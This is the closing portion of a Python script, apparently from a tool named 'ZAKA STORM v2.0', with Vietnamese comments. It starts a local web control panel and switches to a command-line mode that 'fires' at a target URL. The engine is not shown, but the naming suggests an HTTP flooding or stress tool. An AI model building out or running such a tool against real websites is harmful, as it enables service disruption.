def web_main(argv=None):
    ap = argparse.ArgumentParser(description="ZAKA STORM web panel (chi 1 file)")
    ap.add_argument("--host", default="127.0.0.1",
                    help="127.0.0.1 = chi may nay | 0.0.0.0 = mo cho dien thoai/may khac")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--no-browser", action="store_true", help="khong tu mo trinh duyet")
    a = ap.parse_args(argv)

    srv, port = None, a.port
    for i in range(20):  # port ban -> nhay sang port ke tiep
        try:
            srv = _serve(a.host, a.port + i)
            port = a.port + i
            break
        except OSError:
            print(f"[!] port {a.port + i} dang ban, thu {a.port + i + 1}...")
    if srv is None:
        sys.exit(f"[x] Khong tim duoc port trong {a.port}-{a.port + 19}")

    open_host = "127.0.0.1" if a.host in ("0.0.0.0", "::", "") else a.host
    url = f"http://{open_host}:{port}"
    lan = _lan_ip() if a.host in ("0.0.0.0", "::", "") else None

    print(f"""
  ╔═══════════════════════════════════════════════╗
  ║   ZAKA STORM v2.0  —  control panel           ║
  ╚═══════════════════════════════════════════════╝
   file   : {SELF}
   url    : {url}
   aiohttp: {'OK' if aiohttp else 'THIEU (pip install aiohttp)'}
{f'   lan    : http://{lan}:{port}' + chr(10) if lan else ''}   (Ctrl+C de tat)
""")

    if not a.no_browser:
        def _open():
            time.sleep(1.0)
            try:
                webbrowser.open(url)
            except Exception:
                pass
        threading.Thread(target=_open, daemon=True).start()

    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\n[!] tat server")
        stop()
        srv.shutdown()


# ============================================================================
#  DISPATCH
# ============================================================================
def main():
    argv = sys.argv[1:]
    # Co -u/--url  ->  che do CLI (ban thang). Con lai -> web panel.
    if any(x in ("-u", "--url") or x.startswith("--url=") for x in argv):
        engine_main()
    else:
        web_main([x for x in argv if x not in ("web", "panel", "--web", "-w", "serve")])


if __name__ == "__main__":
    main()
